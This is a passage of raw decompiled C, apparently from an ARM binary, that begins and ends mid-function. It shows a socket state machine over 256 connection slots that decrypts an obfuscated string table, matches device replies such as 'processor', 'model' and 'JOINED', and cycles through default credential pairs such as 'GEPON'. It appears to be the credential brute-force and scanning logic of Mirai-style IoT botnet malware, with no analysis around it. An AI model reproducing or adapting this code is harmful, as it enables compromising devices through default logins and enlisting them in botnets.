                    } while( true );
                  }
                  goto LAB_00055804;
                case 10:
                  if ((uint *)0x7 < puVar28) {
                    puVar94 = (uint *)0x0;
                    do {
                      pcVar71 = pcVar93 + (int)puVar94;
                      if (pcVar71[0x1c] == 'r') {
                        cVar74 = pcVar71[0x1d];
                        bVar104 = cVar74 == 'o';
                        if (bVar104) {
                          cVar74 = pcVar71[0x1e];
                        }
                        if (bVar104 && cVar74 == 'c') {
                          cVar74 = pcVar71[0x1f];
                          bVar104 = cVar74 == 'e';
                          if (bVar104) {
                            cVar74 = pcVar71[0x20];
                          }
                          if (bVar104 && cVar74 == 's') {
                            cVar74 = pcVar71[0x21];
                            bVar104 = cVar74 == 's';
                            if (bVar104) {
                              cVar74 = pcVar71[0x22];
                            }
                            if ((bVar104 && cVar74 == 'o') && (pcVar71[0x23] == 'r')) {
                              local_19bc = puVar94 + 2;
                              if (puVar94 != (uint *)0xfffffff7) goto LAB_00051200;
                              break;
                            }
                          }
                        }
                      }
                      puVar94 = (uint *)((int)puVar94 + 1);
                    } while (puVar94 <= puVar28 + -2);
                  }
                  if ((uint *)0x4 < puVar28) {
                    pcVar71 = (char *)0x0;
                    do {
                      pcVar80 = pcVar93 + (int)pcVar71;
                      cVar74 = pcVar80[0x1c];
                      bVar104 = cVar74 == 'm';
                      if (bVar104) {
                        cVar74 = pcVar80[0x1d];
                      }
                      if (bVar104 && cVar74 == 'o') {
                        cVar74 = pcVar80[0x1e];
                        bVar104 = cVar74 == 'd';
                        if (bVar104) {
                          cVar74 = pcVar80[0x1f];
                        }
                        if ((bVar104 && cVar74 == 'e') && (pcVar80[0x20] == 'l'))
                        goto code_r0x000511f4;
                      }
                      pcVar71 = pcVar71 + 1;
                      if ((char *)((int)puVar28 + -5) < pcVar71) break;
                    } while( true );
                  }
                  goto LAB_00055804;
                case 0xb:
                  uVar102 = *puVar56;
                  local_19bc = (uint *)0x0;
                  if (uVar102 != 0) {
LAB_00053778:
                    iVar32 = 1;
                    do {
                      iVar33 = FUN_00056c68(puVar52);
                      if (iVar33 != 0) {
                        puVar28 = (uint *)0x0;
                        goto LAB_0005389c;
                      }
                      uVar97 = 0;
                      iVar33 = 0x40;
                      do {
                        iVar34 = FUN_000649b4(*puVar52,&local_1278,0x1000,0x4040);
                        if (iVar34 < 1) {
                          if ((iVar34 != -1 && iVar34 + 1 < 0 == SCARRY4(iVar34,1)) ||
                             (*piVar44 != 0xb)) {
                            uVar102 = *puVar52;
                            if (uVar102 != 0xffffffff &&
                                (int)(uVar102 + 1) < 0 == SCARRY4(uVar102,1)) {
                              FUN_0006b6d4();
                            }
                            goto LAB_00053950;
                          }
                          break;
                        }
                        uVar97 = iVar34 + uVar97;
                        iVar33 = iVar33 + -1;
                      } while (iVar33 != 0);
                      uVar98 = *puVar56;
                      puVar28 = puVar53;
                      if (uVar97 == 0) {
LAB_00053874:
                        *puVar28 = 0;
                      }
                      else {
                        uVar75 = puVar96[0x10c];
                        iVar33 = (uVar98 - uVar102) * uVar75;
                        if ((iVar33 < 1) || ((iVar33 * 2 & 0x7ffffffeU) <= uVar97))
                        goto LAB_00053874;
                        uVar102 = *puVar53;
                        *puVar53 = uVar102 + 1;
                        if (0 < (int)uVar102) {
                          *puVar53 = 0;
                          if (8 < (int)uVar75) {
                            uVar102 = uVar75 >> 1;
                            if (uVar75 < 0x10) {
                              uVar102 = 8;
                            }
                            uVar98 = 0;
                            puVar96[0x10c] = uVar102;
                            puVar28 = puVar56;
                            goto LAB_00053874;
                          }
                          goto LAB_00053930;
                        }
                      }
                      iVar32 = iVar32 + 1;
                      uVar102 = uVar98;
                    } while (iVar32 != 0x11);
                    puVar28 = (uint *)0x11;
                    goto joined_r0x00051bd4;
                  }
                  *puVar57 = 0;
                  puVar91 = DAT_0009224c;
                  *puVar79 = 0;
                  puVar94 = puVar76;
                  if (*(char *)((int)puVar91 + 0x186) != '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar91[0x60];
                    uVar102 = (uint)(ushort)puVar91[0x61];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      uVar98 = 0;
                      iVar33 = 0;
                      uVar97 = 1;
                      do {
                        uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        bVar50 = *(byte *)((int)&local_278 + iVar32);
                        uVar98 = bVar50 + uVar98;
                        sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
                        iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        bVar2 = *(byte *)((int)&local_278 + iVar34);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
                        iVar33 = (uint)bVar2 + iVar33;
                        *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
                        if (-1 < (int)uVar97) {
                          uVar75 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar78 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (iVar33 + uVar98 & 0xff)) +
                                           (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^
                                 uVar75;
                        uVar97 = uVar78 & 0xff;
                        puVar94 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4 ^
                                          (uVar78 << 3 | uVar97 >> 5));
                        *pbVar100 = (byte)puVar94;
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar75;
                      } while (uVar102 != 0);
                    }
                    puVar28 = (uint *)*puVar90;
                    *(char *)((int)puVar91 + 0x186) = '\0';
                  }
                  pbVar100 = (byte *)puVar91[0x60];
                  local_19bc = (uint *)FUN_0006a0a8(pbVar100);
                  if (local_19bc <= puVar28) {
                    uVar97 = (int)puVar28 - (int)local_19bc;
                    uVar102 = 0;
                    pcVar71 = pcVar70;
                    do {
                      puVar46 = (uint *)0x0;
                      if (local_19bc != (uint *)0x0) {
                        while( true ) {
                          puVar28 = (uint *)(uint)pbVar100[(int)puVar46];
                          if (puVar28 != (uint *)0x3f) {
                            puVar94 = (uint *)(uint)(byte)pcVar71[(int)puVar46];
                          }
                          if (puVar28 != (uint *)0x3f && puVar94 != puVar28) break;
                          puVar46 = (uint *)((int)puVar46 + 1);
                          if (local_19bc == puVar46) goto LAB_0005362c;
                        }
                      }
                      if (puVar46 == local_19bc) {
LAB_0005362c:
                        local_19bc = (uint *)(uVar102 + (int)local_19bc);
                        goto LAB_00053630;
                      }
                      uVar102 = uVar102 + 1;
                      pcVar71 = pcVar71 + 1;
                    } while (uVar102 <= uVar97);
                  }
                  local_19bc = (uint *)0xffffffff;
LAB_00053630:
                  FUN_0003b4d0(&local_1278);
                  uVar102 = (uint)(ushort)puVar91[0x61];
                  FUN_00037950(&local_278,&local_1278,0x100);
                  if (uVar102 != 0) {
                    iVar32 = 0;
                    uVar98 = 0;
                    iVar33 = 0;
                    uVar97 = 1;
                    do {
                      iVar32 = (iVar32 + 1) % 0x100;
                      bVar50 = *(byte *)((int)&local_278 + iVar32);
                      uVar98 = bVar50 + uVar98;
                      sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
                      iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) &
                                                    0xff00));
                      bVar2 = *(byte *)((int)&local_278 + iVar34);
                      *(undefined1 *)((int)&local_278 + iVar32) =
                           *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
                      iVar33 = (uint)bVar2 + iVar33;
                      *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
                      uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                      if (-1 < (int)uVar97) {
                        uVar75 = uVar97 >> 0x1f | uVar97 << 1;
                      }
                      uVar102 = uVar102 - 1;
                      uVar78 = *(byte *)((int)&local_278 +
                                        ((uint)*(byte *)((int)&local_278 + (iVar33 + uVar98 & 0xff))
                                         + (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^
                               uVar75;
                      uVar97 = uVar78 & 0xff;
                      *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                  ((byte)(uVar78 << 3) | (byte)(uVar97 >> 5));
                      puVar28 = (uint *)0xd800a4;
                      pbVar100 = pbVar100 + 1;
                      uVar97 = uVar75;
                    } while (uVar102 != 0);
                  }
                  *(char *)((int)puVar91 + 0x186) = '\x01';
                  if (0 < (int)local_19bc) {
                    iVar32 = FUN_00056380(puVar52);
                    if (iVar32 != 0) {
                      uVar102 = *puVar56;
                      *puVar64 = 300;
                      goto LAB_00053778;
                    }
                    if (-1 < (int)*puVar52) {
                      FUN_0006b6d4();
                    }
                    if (*puVar65 < 3) {
                      iVar32 = (&DAT_00091e08)[*puVar65 * 9];
                      if (0 < iVar32) {
                        (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
                      }
                    }
                    *puVar59 = 0;
                    *puVar65 = 0xffffffff;
                    *puVar58 = 0;
                    if (*puVar57 != 0) {
                      thunk_FUN_000623e0();
                      *puVar57 = 0;
                      *puVar56 = 0;
                      *puVar79 = 0;
                    }
                    if (*puVar61 != 0) {
                      thunk_FUN_000623e0();
                      *puVar61 = 0;
                      *pbVar55 = 0;
                    }
                    *puVar52 = 0xffffffff;
                    goto LAB_00054e58;
                  }
                  goto LAB_00055804;
                case 0xc:
                  local_19bc = (uint *)0x0;
                  if ((char)*puVar43 == '\0') {
                    if (*(char *)((int)DAT_0009224c + 6) != '\0') {
                      FUN_0003b4d0(&local_1278);
                      uVar102 = (uint)(ushort)puVar94[1];
                      pbVar100 = (byte *)*puVar94;
                      FUN_00037950(&local_278,&local_1278,0x100);
                      if (uVar102 != 0) {
                        iVar32 = 0;
                        uVar98 = 0;
                        iVar33 = 0;
                        uVar97 = 1;
                        do {
                          uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                          iVar32 = (iVar32 + 1) % 0x100;
                          bVar50 = *(byte *)((int)&local_278 + iVar32);
                          uVar98 = bVar50 + uVar98;
                          sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
                          iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff
                                                                 ) & 0xff00));
                          bVar2 = *(byte *)((int)&local_278 + iVar34);
                          *(undefined1 *)((int)&local_278 + iVar32) =
                               *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
                          iVar33 = (uint)bVar2 + iVar33;
                          *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
                          if (-1 < (int)uVar97) {
                            uVar75 = uVar97 >> 0x1f | uVar97 << 1;
                          }
                          uVar102 = uVar102 - 1;
                          uVar78 = *(byte *)((int)&local_278 +
                                            ((uint)*(byte *)((int)&local_278 +
                                                            (iVar33 + uVar98 & 0xff)) +
                                             (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^
                                   uVar75;
                          uVar97 = uVar78 & 0xff;
                          *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                      ((byte)(uVar78 << 3) | (byte)(uVar97 >> 5));
                          pbVar100 = pbVar100 + 1;
                          uVar97 = uVar75;
                        } while (uVar102 != 0);
                      }
                      puVar28 = (uint *)*puVar90;
                      *(char *)((int)puVar94 + 6) = '\0';
                    }
                    puVar91 = (uint *)(uint)(ushort)puVar94[1];
                    pbVar100 = (byte *)*puVar94;
                    if (puVar91 <= puVar28) {
                      uVar97 = (int)puVar28 - (int)puVar91;
                      uVar102 = 0;
                      pcVar71 = pcVar70;
                      do {
                        puVar46 = (uint *)0x0;
                        if (puVar91 != (uint *)0x0) {
                          while( true ) {
                            puVar86 = (uint *)(uint)pbVar100[(int)puVar46];
                            if (puVar86 != (uint *)0x3f) {
                              puVar28 = (uint *)(uint)(byte)pcVar71[(int)puVar46];
                            }
                            if (puVar86 != (uint *)0x3f && puVar28 != puVar86) break;
                            puVar46 = (uint *)((int)puVar46 + 1);
                            if (puVar91 == puVar46) goto LAB_00053aa8;
                          }
                        }
                        if (puVar46 == puVar91) {
LAB_00053aa8:
                          puVar28 = (uint *)(uVar102 + (int)puVar91);
                          goto LAB_00053aac;
                        }
                        uVar102 = uVar102 + 1;
                        pcVar71 = pcVar71 + 1;
                      } while (uVar102 <= uVar97);
                    }
                    puVar28 = (uint *)0xffffffff;
LAB_00053aac:
                    FUN_0003b4d0(&local_1278);
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (puVar91 != (uint *)0x0) {
                      iVar32 = 0;
                      bVar50 = 0;
                      cVar74 = '\0';
                      uVar102 = 1;
                      do {
                        iVar32 = (iVar32 + 1) % 0x100;
                        cVar3 = *(char *)((int)&local_278 + iVar32);
                        bVar50 = cVar3 + bVar50;
                        sVar1 = (short)iVar32 + (ushort)bVar50;
                        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        cVar4 = *(char *)((int)&local_278 + iVar33);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uint)bVar50);
                        cVar74 = cVar4 + cVar74;
                        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                        uVar97 = (uVar102 >> 0x1f | uVar102 << 1) ^ 0xd800a4;
                        if (-1 < (int)uVar102) {
                          uVar97 = uVar102 >> 0x1f | uVar102 << 1;
                        }
                        puVar91 = (uint *)((int)puVar91 + -1);
                        uVar98 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (uint)(byte)(cVar74 + bVar50)) +
                                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^
                                 uVar97;
                        uVar102 = uVar98 & 0xff;
                        *pbVar100 = *pbVar100 ^ (byte)(uVar102 >> 4) ^
                                    ((byte)(uVar98 << 3) | (byte)(uVar102 >> 5));
                        pbVar100 = pbVar100 + 1;
                        uVar102 = uVar97;
                      } while (puVar91 != (uint *)0x0);
                    }
                    *(char *)((int)puVar94 + 6) = '\x01';
                    local_19bc = (uint *)((int)puVar28 + 1);
                    if ((uint *)((int)puVar28 + 1) != (uint *)0x0) {
                      local_19bc = puVar28;
                    }
                    if (0 < (int)local_19bc) {
                      *(char *)puVar43 = '\x01';
                      FUN_0005726c(puVar52,1);
                      *puVar64 = 0x14;
                    }
                    puVar28 = puVar43;
                    if ((char)*puVar43 == '\0') goto joined_r0x00051bd4;
                    puVar28 = (uint *)*puVar90;
                  }
                  if ((uint *)0x5 < puVar28) {
                    pcVar71 = (char *)0x0;
                    do {
                      pcVar80 = pcVar93 + (int)pcVar71;
                      if (pcVar80[0x1c] == 'J') {
                        cVar74 = pcVar80[0x1d];
                        bVar104 = cVar74 == 'O';
                        if (bVar104) {
                          cVar74 = pcVar80[0x1e];
                        }
                        if (bVar104 && cVar74 == 'I') {
                          cVar74 = pcVar80[0x1f];
                          bVar104 = cVar74 == 'N';
                          if (bVar104) {
                            cVar74 = pcVar80[0x20];
                          }
                          if ((bVar104 && cVar74 == 'E') && (pcVar80[0x21] == 'D')) {
                            if (pcVar71 != (char *)0xfffffff9) {
                              FUN_0005726c(puVar52,2);
                              if (-1 < (int)*puVar52) {
                                FUN_0006b6d4();
                              }
                              if (*puVar65 < 3) {
                                iVar32 = (&DAT_00091e08)[*puVar65 * 9];
                                if (0 < iVar32) {
                                  (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
                                }
                              }
                              *puVar59 = 0;
                              *puVar65 = 0xffffffff;
                              *puVar58 = 0;
                              if (*puVar57 != 0) {
                                thunk_FUN_000623e0();
                                *puVar57 = 0;
                                *puVar56 = 0;
                                *puVar79 = 0;
                              }
                              if (*puVar61 != 0) {
                                thunk_FUN_000623e0();
                                *puVar61 = 0;
                                *pbVar55 = 0;
                              }
                              *puVar52 = 0xffffffff;
                              *puVar76 = 0;
                              puVar28 = (uint *)0x0;
                              goto joined_r0x00053d40;
                            }
                            break;
                          }
                        }
                      }
                      pcVar71 = pcVar71 + 1;
                    } while (pcVar71 <= (char *)((int)puVar28 + -6));
                  }
                  goto joined_r0x00051bd4;
                case 0xd:
                  puVar91 = puVar90;
                  if (*(char *)((int)DAT_0009224c + 0x196) != '\0') {
                    FUN_0003b4d0(&local_1278);
                    pbVar100 = (byte *)puVar94[100];
                    uVar102 = (uint)(ushort)puVar94[0x65];
                    FUN_00037950(&local_278,&local_1278,0x100);
                    if (uVar102 != 0) {
                      iVar32 = 0;
                      uVar98 = 0;
                      iVar33 = 0;
                      uVar97 = 1;
                      do {
                        uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                        iVar32 = (iVar32 + 1) % 0x100;
                        bVar50 = *(byte *)((int)&local_278 + iVar32);
                        uVar98 = bVar50 + uVar98;
                        sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
                        iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff)
                                                      & 0xff00));
                        bVar2 = *(byte *)((int)&local_278 + iVar34);
                        *(undefined1 *)((int)&local_278 + iVar32) =
                             *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
                        iVar33 = (uint)bVar2 + iVar33;
                        *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
                        if (-1 < (int)uVar97) {
                          uVar75 = uVar97 >> 0x1f | uVar97 << 1;
                        }
                        uVar102 = uVar102 - 1;
                        uVar78 = *(byte *)((int)&local_278 +
                                          ((uint)*(byte *)((int)&local_278 +
                                                          (iVar33 + uVar98 & 0xff)) +
                                           (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^
                                 uVar75;
                        uVar97 = uVar78 & 0xff;
                        puVar91 = (uint *)((uint)*pbVar100 ^ uVar97 >> 4);
                        *pbVar100 = (byte)puVar91 ^ ((byte)(uVar78 << 3) | (byte)(uVar97 >> 5));
                        pbVar100 = pbVar100 + 1;
                        uVar97 = uVar75;
                      } while (uVar102 != 0);
                    }
                    puVar28 = (uint *)*puVar90;
                    *(char *)((int)puVar94 + 0x196) = '\0';
                  }
                  pbVar100 = (byte *)puVar94[100];
                  if ((uint *)0x8 < puVar28) {
                    puVar46 = (uint *)(uint)*pbVar100;
                    pcVar71 = (char *)0x0;
                    do {
                      pcVar80 = pcVar93 + (int)pcVar71;
                      if (puVar46 != (uint *)0x3f) {
                        puVar91 = (uint *)(uint)(byte)pcVar80[0x1c];
                      }
                      if (puVar46 == (uint *)0x3f || puVar91 == puVar46) {
                        puVar86 = (uint *)(uint)pbVar100[1];
                        if (puVar86 != (uint *)0x3f) {
                          puVar91 = (uint *)(uint)(byte)pcVar80[0x1d];
                        }
                        if (puVar86 == (uint *)0x3f || puVar91 == puVar86) {
                          puVar86 = (uint *)(uint)pbVar100[2];
                          if (puVar86 != (uint *)0x3f) {
                            puVar91 = (uint *)(uint)(byte)pcVar80[0x1e];
                          }
                          if (puVar86 == (uint *)0x3f || puVar91 == puVar86) {
                            puVar86 = (uint *)(uint)pbVar100[3];
                            if (puVar86 != (uint *)0x3f) {
                              puVar91 = (uint *)(uint)(byte)pcVar80[0x1f];
                            }
                            if (puVar86 == (uint *)0x3f || puVar91 == puVar86) {
                              puVar86 = (uint *)(uint)pbVar100[4];
                              if (puVar86 != (uint *)0x3f) {
                                puVar91 = (uint *)(uint)(byte)pcVar80[0x20];
                              }
                              if (puVar86 == (uint *)0x3f || puVar91 == puVar86) {
                                puVar86 = (uint *)(uint)pbVar100[5];
                                if (puVar86 != (uint *)0x3f) {
                                  puVar91 = (uint *)(uint)(byte)pcVar80[0x21];
                                }
                                if (puVar86 == (uint *)0x3f || puVar91 == puVar86) {
                                  puVar86 = (uint *)(uint)pbVar100[6];
                                  if (puVar86 != (uint *)0x3f) {
                                    puVar91 = (uint *)(uint)(byte)pcVar80[0x22];
                                  }
                                  if (puVar86 == (uint *)0x3f || puVar91 == puVar86) {
                                    puVar86 = (uint *)(uint)pbVar100[7];
                                    if (puVar86 != (uint *)0x3f) {
                                      puVar91 = (uint *)(uint)(byte)pcVar80[0x23];
                                    }
                                    if (puVar86 == (uint *)0x3f || puVar91 == puVar86) {
                                      pcVar87 = (char *)(uint)pbVar100[8];
                                      if (pcVar87 != (char *)0x3f) {
                                        pcVar80 = (char *)(uint)(byte)pcVar80[0x24];
                                      }
                                      if (pcVar87 == (char *)0x3f || pcVar80 == pcVar87) {
                                        puVar91 = (uint *)(pcVar71 + 9);
                                        goto LAB_00051854;
                                      }
                                    }
                                  }
                                }
                              }
                            }
                          }
                        }
                      }
                      pcVar71 = pcVar71 + 1;
                    } while (pcVar71 <= (char *)((int)puVar28 + -9));
                  }
                  puVar91 = (uint *)0xffffffff;
LAB_00051854:
                  FUN_0003b4d0(&local_1278);
                  uVar102 = (uint)(ushort)puVar94[0x65];
                  FUN_00037950(&local_278,&local_1278,0x100);
                  if (uVar102 != 0) {
                    iVar32 = 0;
                    bVar50 = 0;
                    cVar74 = '\0';
                    uVar97 = 1;
                    do {
                      iVar32 = (iVar32 + 1) % 0x100;
                      cVar3 = *(char *)((int)&local_278 + iVar32);
                      bVar50 = cVar3 + bVar50;
                      sVar1 = (short)iVar32 + (ushort)bVar50;
                      iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) &
                                                    0xff00));
                      cVar4 = *(char *)((int)&local_278 + iVar33);
                      *(undefined1 *)((int)&local_278 + iVar32) =
                           *(undefined1 *)((int)&local_278 + (uint)bVar50);
                      cVar74 = cVar4 + cVar74;
                      *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
                      uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
                      if (-1 < (int)uVar97) {
                        uVar98 = uVar97 >> 0x1f | uVar97 << 1;
                      }
                      uVar102 = uVar102 - 1;
                      uVar75 = *(byte *)((int)&local_278 +
                                        ((uint)*(byte *)((int)&local_278 +
                                                        (uint)(byte)(cVar74 + bVar50)) +
                                         (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^ uVar98
                      ;
                      uVar97 = uVar75 & 0xff;
                      *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^
                                  ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
                      puVar28 = (uint *)0xd800a4;
                      pbVar100 = pbVar100 + 1;
                      uVar97 = uVar98;
                    } while (uVar102 != 0);
                  }
                  *(char *)((int)puVar94 + 0x196) = '\x01';
                  local_19bc = (uint *)((int)puVar91 + 1);
                  if ((uint *)((int)puVar91 + 1) != (uint *)0x0) {
                    local_19bc = puVar91;
                  }
                  if (0 < (int)local_19bc) {
                    uVar22 = FUN_00064768(0x1a);
                    *(ushort *)puVar66 = uVar22;
                    if (*puVar61 == 0) {
                      uVar102 = thunk_FUN_00062e90(0x19c);
                      puVar83 = &DAT_000167a8;
                      *puVar61 = uVar102;
                      while ((iVar32 = FUN_00069db4(*puVar83,&DAT_00012799), iVar32 != 0 ||
                             (iVar32 = FUN_00069db4(puVar83[1],"GEPON"), iVar32 != 0))) {
                        puVar83 = puVar83 + 2;
                      }
                      uVar72 = puVar83[1];
                      *(undefined4 *)(uVar102 + 8) = *puVar83;
                      *(undefined4 *)(uVar102 + 0xc) = uVar72;
                      *(undefined1 *)(*puVar61 + 0x198) = 1;
                    }
                    uVar102 = *puVar52;
                    *pcVar60 = '\0';
                    if (-1 < (int)uVar102) {
                      FUN_0006b6d4();
                    }
                    if (*puVar65 < 3) {
                      iVar32 = (&DAT_00091e08)[*puVar65 * 9];
                      if (0 < iVar32) {
                        (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
                      }
                    }
                    *puVar59 = 0;
                    *puVar65 = 0xffffffff;
                    *puVar58 = 0;
                    if (*puVar57 != 0) {
                      thunk_FUN_000623e0();
                      *puVar57 = 0;
                      *puVar56 = 0;
                      *puVar79 = 0;
                    }
                    *puVar52 = 0xffffffff;
                    *puVar76 = 0;
                    local_1270[0] = '\0';
                    local_126c = 0;
                    if (*puVar52 != 0xffffffff) {
                      FUN_0006b6d4();
                    }
                    uVar102 = FUN_00064b78(2,1,0);
                    *puVar52 = uVar102;
                    uVar19 = DAT_000519e8;
                    uVar107 = DAT_000519e0;
                    puVar28 = (uint *)0x1;
                    if (uVar102 != 0xffffffff) {
                      *puVar57 = 0;
                      *puVar90 = 0;
                      *puVar59 = 0;
                      *puVar58 = 0;
                      *puVar65 = 0xffffffff;
                      *(char *)puVar43 = '\0';
                      *(undefined8 *)puVar56 = uVar107;
                      *(undefined8 *)(puVar96 + 0x10c) = uVar19;
                      FUN_00069918(puVar68,0,0x400);
                      *pcVar54 = '\0';
                      uVar97 = FUN_00061e18(uVar102,3,0);
                      FUN_00061e18(uVar102,4,uVar97 | 0x800);
                      *puVar76 = 1;
                      uVar102 = *puVar52;
                      *puVar67 = DAT_000922b8;
                      local_1278._2_6_ = (uint6)(ushort)*puVar66;
                      local_1278 = CONCAT62(local_1278._2_6_,2);
                      local_1278 = CONCAT44(*puVar62,(uint)local_1278);
                      FUN_000646ac(uVar102,&local_1278);
                    }
                    goto joined_r0x00051bd4;
                  }
                  goto LAB_00055804;
                default:
                  goto switchD_0004fdc8_default;
                }
                goto LAB_00054130;
              }
              if (*piVar44 != 0xb) {
                uVar102 = *puVar52;
                goto joined_r0x00056170;
              }
            }
          }
        }
        else {
          local_1278 = local_1278 & 0xffffffff00000000;
          local_278 = CONCAT44(local_278._4_4_,4);
          iVar32 = FUN_00064714(*puVar52,&local_1278);
          if ((uint)local_1278 == 0 && iVar32 == 0) {
            FUN_00064a14(*puVar52,&DAT_000166a4,0x14);
            *puVar76 = 2;
            uVar102 = DAT_000922b8;
            puVar96[6] = 0;
            puVar96[1] = uVar102;
          }
          else {
            if (-1 < (int)*puVar52) {
              FUN_0006b6d4();
            }
            uVar102 = puVar96[0x110];
            if (uVar102 < 3) {
              iVar32 = (&DAT_00091e08)[uVar102 * 9];
              if (0 < iVar32) {
                (&DAT_00091e08)[uVar102 * 9] = iVar32 + -1;
              }
            }
            puVar96[0x110] = 0xffffffff;
            puVar96[0x10e] = 0;
            puVar96[0x10f] = 0;
            if (puVar96[0x109] != 0) {
              thunk_FUN_000623e0();
              puVar96[0x109] = 0;
              puVar96[0x10a] = 0;
              puVar96[0x10b] = 0;
            }
            puVar28 = puVar96 + 0x112;
            if (*puVar28 != 0) {
              thunk_FUN_000623e0();
              *puVar28 = 0;
              *(char *)((int)puVar96 + 0x445) = '\0';
            }
            *puVar52 = 0xffffffff;
            *puVar76 = 0;
          }
        }
      }
    }
LAB_0004f918:
    uVar107 = CONCAT44(DAT_000922bc,DAT_000922b8);
    iVar26 = iVar26 + 0x450;
    local_19e0 = local_19e0 + 0x450;
    iVar24 = iVar24 + 1;
    local_19dc = local_19dc + 0x450;
  } while (iVar24 != 0x100);
  goto LAB_0004e898;
switchD_0004fdc8_default:
  goto joined_r0x00055130;
LAB_0005389c:
  do {
    iVar32 = FUN_00064a14(*puVar52,(char *)((int)puVar28 + 0x154c5),0x50 - (int)puVar28);
    if (iVar32 < 1) {
      if ((iVar32 != -1 && iVar32 + 1 < 0 == SCARRY4(iVar32,1)) || (*piVar44 != 0xb))
      goto LAB_00053930;
      local_1278 = CONCAT44(uVar30,uVar51);
      local_1268 = uVar51;
      uStack_1264 = uVar30;
      local_1258 = uVar51;
      uStack_1254 = uVar30;
      local_1248 = uVar51;
      uStack_1244 = uVar30;
      local_1238 = uVar51;
      uStack_1234 = uVar30;
      local_1228 = uVar51;
      uStack_1224 = uVar30;
      local_1218 = uVar51;
      uStack_1214 = uVar30;
      local_1208 = uVar51;
      uStack_1204 = uVar30;
      uStack_11f8 = uVar82;
      uStack_11f4 = uVar105;
      uVar102 = *puVar52;
      *(uint *)((int)&local_1278 + (uVar102 >> 5) * 4) =
           *(uint *)((int)&local_1278 + (uVar102 >> 5) * 4) | 1 << (uVar102 & 0x1f);
      local_278 = uVar12;
      local_270 = uVar13;
      iVar32 = FUN_00065204(uVar102 + 1,0,&local_1278);
      if (iVar32 < 1) goto LAB_00053930;
    }
    else {
      puVar28 = (uint *)(iVar32 + (int)puVar28);
    }
  } while (puVar28 < (uint *)0x50);
  *puVar64 = 0x78;
  *puVar76 = 0xc;
joined_r0x00051bd4:
  if ((int)local_19bc < 1) goto LAB_00055804;
LAB_00054130:
  puVar28 = (uint *)*puVar90;
  if ((int)puVar28 <= (int)local_19bc) {
    local_19bc = puVar28;
  }
  puVar28 = (uint *)((int)puVar28 - (int)local_19bc);
  *puVar90 = (uint)puVar28;
  FUN_000695b4(puVar68,(char *)((int)puVar68 + (int)local_19bc),puVar28);
  goto LAB_0004fdb4;
LAB_00053930:
  if (-1 < (int)*puVar52) {
    FUN_0006b6d4();
  }
LAB_00053950:
  if (*puVar65 < 3) {
    iVar32 = (&DAT_00091e08)[*puVar65 * 9];
    if (0 < iVar32) {
      (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
    }
  }
  *puVar59 = 0;
  *puVar65 = 0xffffffff;
  *puVar58 = 0;
  if (*puVar57 != 0) {
    thunk_FUN_000623e0();
    *puVar57 = 0;
    *puVar56 = 0;
    *puVar79 = 0;
  }
  if (*puVar61 != 0) {
    thunk_FUN_000623e0();
    *puVar61 = 0;
    *pbVar55 = 0;
  }
  *puVar76 = 0;
  *puVar52 = 0xffffffff;
  puVar28 = puVar76;
  goto joined_r0x00051bd4;
code_r0x000511f4:
  local_19bc = (uint *)(pcVar71 + 5);
